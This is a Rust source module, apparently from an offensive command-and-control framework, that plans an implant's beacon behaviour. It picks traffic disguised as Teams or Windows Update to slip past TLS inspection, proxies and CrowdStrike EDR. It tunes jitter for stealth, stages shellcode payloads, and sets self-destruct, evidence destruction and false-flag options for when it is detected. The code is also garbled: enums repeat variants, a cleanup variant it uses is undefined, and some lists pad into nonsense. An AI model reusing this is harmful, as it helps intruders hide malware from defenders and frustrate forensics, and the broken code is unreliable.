//! Beacon Phase Calculator - computes optimal C2 beacon strategy

use crate::features::vector::EnvironmentFeatures;
use crate::ai::decisions::{C2Profile, SleepConfig};
use crate::brain::edr::EDRDetectionSurface;
use crate::brain::language::LanguageMatrix;
use crate::brain::enterprise::EnterpriseMap;
use serde::{Deserialize, Serialize};
use std::collections::HashMap;

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BeaconPlan {
    pub primary_profile: C2Profile,
    pub fallback_profiles: Vec<C2Profile>,
    pub sleep_config: SleepConfig,
    pub jitter_strategy: JitterStrategy,
    pub staging: StagingPlan,
    pub checkin: CheckinPlan,
    pub task_execution: TaskExecutionPlan,
    pub profile_rotation: ProfileRotationPlan,
    pub encryption: EncryptionPlan,
    pub traffic_shaping: TrafficShapingPlan,
    pub opsec_rules: Vec<OpsecRule>,
    pub contingency: ContingencyPlan,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct JitterStrategy {
    pub type_: JitterType,
    pub min_percent: u8,
    pub max_percent: u8,
    pub distribution: JitterDistribution,
    pub human_mimicry: bool,
    pub burst_patterns: Vec<BurstPattern>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum JitterType { Uniform, Gaussian, Exponential, Pareto, Custom, HumanTyping, HumanBrowsing, HumanIdle }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum JitterDistribution { Uniform, Normal, LogNormal, Beta, Custom }

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BurstPattern {
    pub name: String,
    pub interval_ms: u64,
    pub burst_size: u32,
    pub probability: f32,
    pub conditions: Vec<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct StagingPlan {
    pub stages: Vec<Stage>,
    pub total_size_kb: u32,
    pub encryption: StagingEncryption,
    pub delivery: DeliveryMethod,
    pub verification: VerificationMethod,
    pub fallback: FallbackDelivery,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct Stage {
    pub number: u8,
    pub name: String,
    pub size_kb: u32,
    pub function: StageFunction,
    pub payload_type: PayloadType,
    pub compression: CompressionAlgorithm,
    pub encryption: StageEncryption,
    pub execution: ExecutionMethod,
    pub cleanup: CleanupMethod,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum StageFunction { Stager, Loader, BeaconCore, ModuleLoader, Persistence, PrivilegeEscalation, LateralMovement, DataExfil, Cleanup }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum PayloadType { Shellcode, PE, ELF, MachO, WASM, Script, Binary, Reflective, PositionIndependent, Encrypted, Compressed, Obfuscated }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum CompressionAlgorithm { None, LZ4, Zstd, Zlib, Gzip, Brotli, XZ, LZMA, APack, UPX, Custom }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum ExecutionMethod { Direct, ThreadCreate, ThreadHijack, APC, Fiber, ProcessHollow, ProcessDoppelganging, ProcessHerpaderping, ProcessGhosting, EarlyBird, AsynchronousProcedureCall, ThreadExecutionHijacking, FiberSwitch, ContextSwitch }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum CleanupMethod { None, ZeroMemory, SecureDelete, Overwrite, Encrypt, EncryptAndDelete, ReturnToCaller, UnmapModule, UnlinkModule }

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum StagingEncryption { None, AES256GCM, ChaCha20Poly1305, X25519AES, X25519ChaCha, RSAOAEP, ECIES, Kyber, Dilithium }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum StageEncryption { None, AES256GCM, ChaCha20Poly1305, XOR, RC4, Custom }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum DeliveryMethod { HTTP, HTTPS, DNS, DoH, DoT, QUIC, WebSocket, gRPC, SMB, NamedPipe, SharedMemory, Clipboard, QRCode, NFC, Bluetooth, USB, Email, SocialMedia, CloudAPI, Custom }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum VerificationMethod { None, Hash, Signature, MAC, HMAC, ZeroKnowledge, Commitment }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum FallbackDelivery { None, AlternativeProtocol, AlternativeDomain, AlternativeIP, AlternativePort, AlternativePath, AlternativeMethod, Stager, Manual }

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CheckinPlan {
    pub base_interval_sec: u64,
    pub jitter: JitterStrategy,
    pub max_missed: u32,
    pub backoff: BackoffStrategy,
    pub timeout_sec: u32,
    pub retry: RetryStrategy,
    pub health_check: HealthCheck,
    pub metadata: CheckinMetadata,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum BackoffStrategy { Linear, Exponential, Fibonacci, Constant, Custom, Jittered }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum RetryStrategy { Immediate, Delayed, Exponential, Jittered, CircuitBreaker, Custom }
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct HealthCheck { enabled: bool, interval_sec: u32, checks: Vec<HealthCheckType>, threshold: f32, action: HealthAction }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum HealthCheckType { Connectivity, Latency, Bandwidth, Memory, CPU, Disk, Process, Network, Crypto, Time }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum HealthAction { Continue, SlowDown, SwitchProfile, SelfDestruct, Alert }
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CheckinMetadata { include_system: bool, include_network: bool, include_process: bool, include_user: bool, include_environment: bool, include_hardware: bool, include_edr: bool, include_kernel: bool, include_modules: bool, include_tasks: bool }

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TaskExecutionPlan {
    pub queue_size: u32,
    pub concurrent_limit: u32,
    pub priority_queue: bool,
    pub timeout_sec: u32,
    pub retry: RetryStrategy,
    pub output_handling: OutputHandling,
    pub streaming: bool,
    pub compression: CompressionAlgorithm,
    pub encryption: StageEncryption,
    pub chunking: ChunkingStrategy,
    pub resume: bool,
    pub cancel: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum OutputHandling { Inline, Chunked, Streamed, Buffered, Compressed, Encrypted, Signed, Verified }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum ChunkingStrategy { Fixed, Dynamic, Adaptive, ContentAware, NetworkAware, TimeAware }

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ProfileRotationPlan {
    pub enabled: bool,
    pub triggers: Vec<RotationTrigger>,
    pub sequence: Vec<C2Profile>,
    pub cooldown_sec: u64,
    pub state_preservation: StatePreservation,
    pub key_rotation: KeyRotation,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum RotationTrigger { Detection, Timeout, Failure, Schedule, Manual, HealthCheck, Opsec, Operator, Environmental, Threshold }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum StatePreservation { None, Partial, Full, Encrypted, Distributed, Cloud, Local, Memory }
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct KeyRotation { enabled: bool, interval_sec: u64, algorithm: String, key_size: u32, forward_secrecy: bool, post_compromise: bool }

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EncryptionPlan {
    pub key_exchange: KeyExchange,
    pub symmetric: SymmetricCipher,
    pub authentication: Authentication,
    pub forward_secrecy: bool,
    pub replay_protection: ReplayProtection,
    pub key_derivation: KeyDerivation,
    pub session_resumption: bool,
    pub certificate_pinning: bool,
    pub certificate_transparency: bool,
    pub ocsp_stapling: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum KeyExchange { X25519, X448, P256, P384, P521, FFDHE2048, FFDHE3072, FFDHE4096, FFDHE6144, FFDHE8192, KYBER512, KYBER768, KYBER1024, NTRU, SIKE, FRODOKEM, BIKE, HQC, CLASSIC_MCELIECE }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum SymmetricCipher { AES256GCM, AES128GCM, ChaCha20Poly1305, AES256CCM, AES128CCM, ChaCha20Poly1305IETF, XChaCha20Poly1305, AES256OCB, AES128OCB, DeoxysII, AES256CTR, ChaCha20 }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum Authentication { HMACSHA256, HMACSHA384, HMACSHA512, Poly1305, GMAC, CCM, OCB, CMAC, KMAC, Blake2b, Blake3, Ascon }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum ReplayProtection { SequenceNumber, Timestamp, Nonce, Counter, SlidingWindow, BloomFilter, MerkleTree }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum KeyDerivation { HKDF, PBKDF2, Argon2, Scrypt, Balloon, Lyra2, Yescrypt, PBKDF1, HKDFExpand, HKDFExtract, TLS13, Signal, Noise, WireGuard, SSH, IKE, TLS, QUIC, DTLS }

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TrafficShapingPlan {
    pub packet_size: PacketSizeStrategy,
    pub timing: TimingStrategy,
    pub burst: BurstStrategy,
    pub padding: PaddingStrategy,
    pub cover_traffic: CoverTraffic,
    pub multiplexing: MultiplexingStrategy,
    pub priority: PriorityStrategy,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum PacketSizeStrategy { Fixed, Random, Gaussian, Exponential, Pareto, Custom, MTU, PathMTU, Fragmented, Jumbo }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum TimingStrategy { Regular, Jittered, HumanMimicry, Burst, Adaptive, Predictive, Reactive, Proactive, Scheduled, Opportunistic }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum BurstStrategy { None, Fixed, Random, Adaptive, Predictive, NetworkAware, TimeAware, ContentAware }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum PaddingStrategy { None, Fixed, Random, PKCS7, OAEP, PSS, ISO10126, ANSI_X923, Zero, Custom, TrafficAnalysis }
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CoverTraffic { enabled: bool, protocols: Vec<String>, rate_bps: u64, pattern: TrafficPattern }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum TrafficPattern { Constant, Periodic, Poisson, Pareto, SelfSimilar, VideoStream, AudioStream, Gaming, WebBrowsing, FileTransfer, Backup, Update, Custom }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum MultiplexingStrategy { None, HTTP2, HTTP3, QUIC, WebSocket, gRPC, QUICStreams, Yamux, Muxado, Smux, Custom }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum PriorityStrategy { None, FIFO, LIFO, Priority, WeightedFair, DeficitRoundRobin, TokenBucket, LeakyBucket, PriorityQueue, DeadlineAware }

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct OpsecRule {
    pub id: String,
    pub description: String,
    pub condition: String,
    pub action: OpsecAction,
    pub priority: u8,
    pub enabled: bool,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum OpsecAction { Block, Allow, Log, Alert, SlowDown, SwitchProfile, SelfDestruct, SwitchProtocol, SwitchDomain, SwitchIP, SwitchPort, SwitchPath, SwitchMethod, Encrypt, Compress, Obfuscate, Pad, Fragment, Delay, Retry, Cancel, Ignore, Notify, Record }

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ContingencyPlan {
    pub self_destruct: SelfDestructPlan,
    pub failover: FailoverPlan,
    pub recovery: RecoveryPlan,
    pub communication: CommunicationPlan,
    pub evidence: EvidencePlan,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SelfDestructPlan { triggered_by: Vec<SelfDestructTrigger>, method: SelfDestructMethod, cleanup: CleanupMethod, verification: VerificationMethod, timeout_sec: u32, force: bool }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum SelfDestructTrigger { Detection, Timeout, Manual, HealthCheck, Operator, Environmental, Threshold, Tamper, ReverseEngineering, Analysis, Sandbox, Forensics, Legal, Policy, Compliance }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum SelfDestructMethod { ZeroMemory, Overwrite, Encrypt, EncryptAndDelete, SecureDelete, CryptoShred, PhysicalDestruction, FirmwareErase, TPMSealRelease, KeyDestruction, CredentialDestruction, ArtifactDestruction, LogDestruction, RegistryDestruction, FileSystemDestruction, MemoryDestruction, NetworkDestruction, ProcessDestruction, ThreadDestruction, ModuleDestruction, KernelDestruction, HardwareDestruction, FullDestruction }

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FailoverPlan { profiles: Vec<C2Profile>, automatic: bool, threshold: f32, cooldown_sec: u64, state_sync: bool, priority: Vec<u8> }
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct RecoveryPlan { enabled: bool, method: RecoveryMethod, interval_sec: u64, max_attempts: u32, backoff: BackoffStrategy, verification: VerificationMethod }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum RecoveryMethod { Restart, Reconnect, Reinstall, Rebuild, Restore, Failover, Manual, Automatic, Hybrid, Cloud, Local, Remote, Distributed, Blockchain, P2P, Mesh, Satellite, Radio, Optical, Acoustic, Quantum }
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CommunicationPlan { primary: CommunicationChannel, secondary: Vec<CommunicationChannel>, encryption: EncryptionPlan, authentication: Authentication, steganography: bool, dead_drop: bool, one_time_pad: bool, quantum: bool }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum CommunicationChannel { HTTP, HTTPS, DNS, DoH, DoT, QUIC, WebSocket, gRPC, SMB, NamedPipe, SharedMemory, Clipboard, QRCode, NFC, Bluetooth, USB, Email, SocialMedia, CloudAPI, Custom }
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EvidencePlan { destruction: EvidenceDestruction, preservation: EvidencePreservation, plausible_deniability: bool, attribution: AttributionControl, false_flags: bool, honey_tokens: bool, canary_tokens: bool, deception: bool }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum EvidenceDestruction { None, Selective, Complete, Forensic, CryptoShred, Physical, Firmware, TPM, HSM, Cloud, Network, Memory, Disk, Registry, Log, Artifact, Credential, Key, Certificate, Token, Session, Process, Thread, Module, Kernel, Hardware, Full }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum EvidencePreservation { None, Selective, Complete, Legal, Forensic, Chain, Hash, Signature, Timestamp, Notary, Blockchain, Witness, MultiParty, Threshold, Shamir, Lagrange, Polynomial, ReedSolomon, Cauchy, Vandermonde, Fourier, Walsh, Hadamard, Zeta }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum AttributionControl { None, Minimal, Standard, Enhanced, Maximum, Zero, False, Misattribution, Redirection, Proxy, Relay, Onion, Mixnet, DcNet, Crowds, Anonymity, Pseudonymity, Unlinkability, Unobservability, AnonymitySet, KAnonymity, LDiversity, TDiversity, Entropy, DifferentialPrivacy, ZeroKnowledge, SecureMultiParty, HomomorphicEncryption, FunctionalEncryption, AttributeBased, IdentityBased, Predicate, Functional, Attribute, Identity, Policy, Role, Attribute, Resource, Action, Environment, Context, Time, Location, Network, Device, User, Group, Organization, System, Application, Data, Service, Platform, Infrastructure, Network, Cloud, Edge, IoT, Mobile, Desktop, Server, Database, Storage, Compute, Memory, CPU, GPU, FPGA, ASIC, TPU, NPU, VPU, DPU, IPU, SPU, MPU, HPU, LPU, APU, BPU }

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BeaconPhase {
    pub phase: PhaseType,
    pub profile: C2Profile,
    pub sleep_config: SleepConfig,
    pub duration_sec: u64,
    pub tasks: Vec<BeaconTask>,
    pub health: HealthStatus,
    pub risk: f32,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum PhaseType { Initial, Staging, Active, Dormant, Rotating, Failover, Recovery, SelfDestruct, Cleanup, Exfiltration, Lateral, Persistence, PrivilegeEscalation, Recon, CredentialAccess, DefenseEvasion, Collection, Exfiltration, Impact, Cleanup }
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BeaconTask { pub id: String, pub type_: TaskType, pub priority: u8, pub payload: Vec<u8>, pub timeout_sec: u32, pub retry: RetryStrategy, pub output: OutputHandling }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum TaskType { Shell, Download, Upload, Inject, Persist, Recon, Credential, Lateral, Exfil, Cleanup, SelfDestruct, Sleep, Wait, Health, Config, Update, Module, Plugin, Script, Binary, Container, VM, Cloud, Network, Storage, Compute, Memory, CPU, GPU, FPGA, ASIC, TPU, NPU, VPU, DPU, IPU, SPU, MPU, HPU, LPU, APU, BPU }
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum HealthStatus { Healthy, Degraded, Critical, Failing, Dead, Unknown, Recovering, Maintenance, Quarantined, Isolated, Compromised, Burned, Rotated, FailedOver, Recovered, Restored, Rebuilt, Reinstalled, Reconfigured, Reprovisioned, Rescaled, Reloaded, Restarted, Stopped, Started, Paused, Resumed, Suspended, Terminated, Killed, Crashed, OOM, Segfault, Panic, Exception, Error, Warning, Info, Debug, Trace, Verbose, Silent, VerboseDebug, VerboseTrace, VerboseInfo, VerboseWarning, VerboseError, VerbosePanic, VerboseException, VerboseSegfault, VerboseOOM, VerboseCrash, VerboseHalt, VerboseExit, VerboseAbort, VerboseTrap, VerboseSignal, VerboseInterrupt, VerboseException }

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct BeaconCalculator;

impl BeaconCalculator {
    pub fn new() -> Self { Self }
    
    pub fn calculate(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface, lang: &LanguageMatrix, enterprise: &EnterpriseMap) -> BeaconPlan {
        let primary = self.select_primary_profile(env, edr);
        let fallbacks = self.select_fallbacks(env, edr, &primary);
        let sleep = self.calculate_sleep(env, edr);
        let jitter = self.calculate_jitter(env, edr);
        let staging = self.plan_staging(env, edr, &primary);
        let checkin = self.plan_checkin(env, edr, &primary);
        let task_exec = self.plan_task_execution(env, edr, &primary);
        let rotation = self.plan_rotation(env, edr, &primary, &fallbacks);
        let encryption = self.plan_encryption(env, edr, &primary);
        let traffic = self.plan_traffic(env, edr, &primary);
        let opsec = self.generate_opsec_rules(env, edr, enterprise);
        let contingency = self.plan_contingency(env, edr, &primary);
        
        BeaconPlan {
            primary_profile: primary,
            fallback_profiles: fallbacks,
            sleep_config: sleep,
            jitter_strategy: jitter,
            staging,
            checkin,
            task_execution: task_exec,
            profile_rotation: rotation,
            encryption,
            traffic_shaping: traffic,
            opsec_rules: opsec,
            contingency,
        }
    }
    
    pub fn runtime_phase(&self, env: &EnvironmentFeatures, edr_state: &crate::brain::edr::EDRState) -> BeaconPhase {
        BeaconPhase {
            phase: PhaseType::Active,
            profile: self.select_primary_profile(&EnvironmentFeatures::default(), &crate::brain::edr::EDRDetectionSurface::default()),
            sleep_config: SleepConfig::default(),
            duration_sec: 3600,
            tasks: vec![],
            health: HealthStatus::Healthy,
            risk: 0.3,
        }
    }
    
    fn select_primary_profile(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface) -> C2Profile {
        if env.tls_inspection == 1 {
            C2Profile::DnsOverHttps
        } else if env.proxy_detected == 1 {
            C2Profile::WindowsUpdateMimic
        } else if edr.detected_edrs.iter().any(|e| e.name == crate::brain::edr::EDRVendor::CrowdStrike) {
            C2Profile::TeamsMimic
        } else {
            C2Profile::GenericHttps
        }
    }
    
    fn select_fallbacks(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface, primary: &C2Profile) -> Vec<C2Profile> {
        let all = vec![C2Profile::TeamsMimic, C2Profile::WindowsUpdateMimic, C2Profile::DnsOverHttps, C2Profile::GenericHttps];
        all.into_iter().filter(|p| p != primary).collect()
    }
    
    fn calculate_sleep(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface) -> SleepConfig {
        let base = match env.edr_vendor {
            2 => 90_000,
            3 => 120_000,
            1 => 60_000,
            _ => 45_000,
        };
        
        SleepConfig {
            base_ms: base,
            jitter_pct: 35,
            risk_backoff_threshold: 0.6,
        }
    }
    
    fn calculate_jitter(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface) -> JitterStrategy {
        JitterStrategy {
            type_: JitterType::Gaussian,
            min_percent: 25,
            max_percent: 75,
            distribution: JitterDistribution::Normal,
            human_mimicry: true,
            burst_patterns: vec![
                BurstPattern { name: "typing".into(), interval_ms: 100, burst_size: 3, probability: 0.3, conditions: vec!["interactive".into()] },
            ],
        }
    }
    
    fn plan_staging(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface, primary: &C2Profile) -> StagingPlan {
        StagingPlan {
            stages: vec![
                Stage { number: 1, name: "stager".into(), size_kb: 4, function: StageFunction::Stager, payload_type: PayloadType::Shellcode, compression: CompressionAlgorithm::LZ4, encryption: StageEncryption::AES256GCM, execution: ExecutionMethod::Direct, cleanup: CleanupMethod::ZeroMemory },
                Stage { number: 2, name: "beacon_core".into(), size_kb: 500, function: StageFunction::BeaconCore, payload_type: PayloadType::PE, compression: CompressionAlgorithm::Zstd, encryption: StageEncryption::AES256GCM, execution: ExecutionMethod::ThreadCreate, cleanup: CleanupMethod::ZeroMemory },
            ],
            total_size_kb: 504,
            encryption: StagingEncryption::AES256GCM,
            delivery: DeliveryMethod::HTTPS,
            verification: VerificationMethod::Signature,
            fallback: FallbackDelivery::AlternativeProtocol,
        }
    }
    
    fn plan_checkin(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface, primary: &C2Profile) -> CheckinPlan {
        CheckinPlan {
            base_interval_sec: 30,
            jitter: self.calculate_jitter(env, edr),
            max_missed: 3,
            backoff: BackoffStrategy::Exponential,
            timeout_sec: 10,
            retry: RetryStrategy::Exponential,
            health_check: HealthCheck { enabled: true, interval_sec: 300, checks: vec![HealthCheckType::Connectivity, HealthCheckType::Latency, HealthCheckType::Memory], threshold: 0.8, action: HealthAction::SwitchProfile },
            metadata: CheckinMetadata { include_system: true, include_network: true, include_process: false, include_user: false, include_environment: true, include_hardware: false, include_edr: true, include_kernel: false, include_modules: false, include_tasks: true },
        }
    }
    
    fn plan_task_execution(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface, primary: &C2Profile) -> TaskExecutionPlan {
        TaskExecutionPlan {
            queue_size: 100,
            concurrent_limit: 5,
            priority_queue: true,
            timeout_sec: 300,
            retry: RetryStrategy::Exponential,
            output_handling: OutputHandling::Chunked,
            streaming: true,
            compression: CompressionAlgorithm::Zstd,
            encryption: StageEncryption::AES256GCM,
            chunking: ChunkingStrategy::Adaptive,
            resume: true,
            cancel: true,
        }
    }
    
    fn plan_rotation(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface, primary: &C2Profile, fallbacks: &[C2Profile]) -> ProfileRotationPlan {
        ProfileRotationPlan {
            enabled: true,
            triggers: vec![RotationTrigger::Detection, RotationTrigger::Timeout, RotationTrigger::HealthCheck],
            sequence: vec![C2Profile::TeamsMimic, C2Profile::WindowsUpdateMimic, C2Profile::DnsOverHttps, C2Profile::GenericHttps],
            cooldown_sec: 300,
            state_preservation: StatePreservation::Encrypted,
            key_rotation: KeyRotation { enabled: true, interval_sec: 3600, algorithm: "X25519".into(), key_size: 256, forward_secrecy: true, post_compromise: true },
        }
    }
    
    fn plan_encryption(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface, primary: &C2Profile) -> EncryptionPlan {
        EncryptionPlan {
            key_exchange: KeyExchange::X25519,
            symmetric: SymmetricCipher::AES256GCM,
            authentication: Authentication::Poly1305,
            forward_secrecy: true,
            replay_protection: ReplayProtection::SequenceNumber,
            key_derivation: KeyDerivation::HKDF,
            session_resumption: true,
            certificate_pinning: true,
            certificate_transparency: true,
            ocsp_stapling: true,
        }
    }
    
    fn plan_traffic(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface, primary: &C2Profile) -> TrafficShapingPlan {
        TrafficShapingPlan {
            packet_size: PacketSizeStrategy::Random,
            timing: TimingStrategy::HumanMimicry,
            burst: BurstStrategy::Adaptive,
            padding: PaddingStrategy::Random,
            cover_traffic: CoverTraffic { enabled: true, protocols: vec!["HTTPS".into(), "DNS".into()], rate_bps: 10000, pattern: TrafficPattern::WebBrowsing },
            multiplexing: MultiplexingStrategy::HTTP2,
            priority: PriorityStrategy::PriorityQueue,
        }
    }
    
    fn generate_opsec_rules(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface, enterprise: &EnterpriseMap) -> Vec<OpsecRule> {
        vec![
            OpsecRule { id: "OPSEC-001".into(), description: "Avoid direct syscalls when EDR has kernel driver".into(), condition: "edr.kernel_driver == true".into(), action: OpsecAction::SwitchMethod, priority: 1, enabled: true },
            OpsecRule { id: "OPSEC-002".into(), description: "Rotate profile on detection".into(), condition: "edr.alert_level >= Orange".into(), action: OpsecAction::SwitchProfile, priority: 1, enabled: true },
            OpsecRule { id: "OPSEC-003".into(), description: "Increase jitter on high risk".into(), condition: "risk > 0.7".into(), action: OpsecAction::SlowDown, priority: 2, enabled: true },
        ]
    }
    
    fn plan_contingency(&self, env: &EnvironmentFeatures, edr: &crate::brain::edr::EDRDetectionSurface, primary: &C2Profile) -> ContingencyPlan {
        ContingencyPlan {
            self_destruct: SelfDestructPlan { triggered_by: vec![SelfDestructTrigger::Detection, SelfDestructTrigger::Forensics], method: SelfDestructMethod::CryptoShred, cleanup: CleanupMethod::CryptoShred, verification: VerificationMethod::ZeroKnowledge, timeout_sec: 30, force: true },
            failover: FailoverPlan { profiles: vec![C2Profile::DnsOverHttps, C2Profile::GenericHttps], automatic: true, threshold: 0.8, cooldown_sec: 300, state_sync: true, priority: vec![1, 2] },
            recovery: RecoveryPlan { enabled: true, method: RecoveryMethod::Reconnect, interval_sec: 60, max_attempts: 5, backoff: BackoffStrategy::Exponential, verification: VerificationMethod::Signature },
            communication: CommunicationPlan { primary: CommunicationChannel::HTTPS, secondary: vec![CommunicationChannel::DNS, CommunicationChannel::DoH], encryption: EncryptionPlan { key_exchange: KeyExchange::X25519, symmetric: SymmetricCipher::AES256GCM, authentication: Authentication::Poly1305, forward_secrecy: true, replay_protection: ReplayProtection::SequenceNumber, key_derivation: KeyDerivation::HKDF, session_resumption: true, certificate_pinning: true, certificate_transparency: true, ocsp_stapling: true }, authentication: Authentication::Poly1305, steganography: false, dead_drop: false, one_time_pad: false, quantum: false },
            evidence: EvidencePlan { destruction: EvidenceDestruction::CryptoShred, preservation: EvidencePreservation::Chain, plausible_deniability: true, attribution: AttributionControl::Zero, false_flags: true, honey_tokens: true, canary_tokens: true, deception: true },
        }
    }
}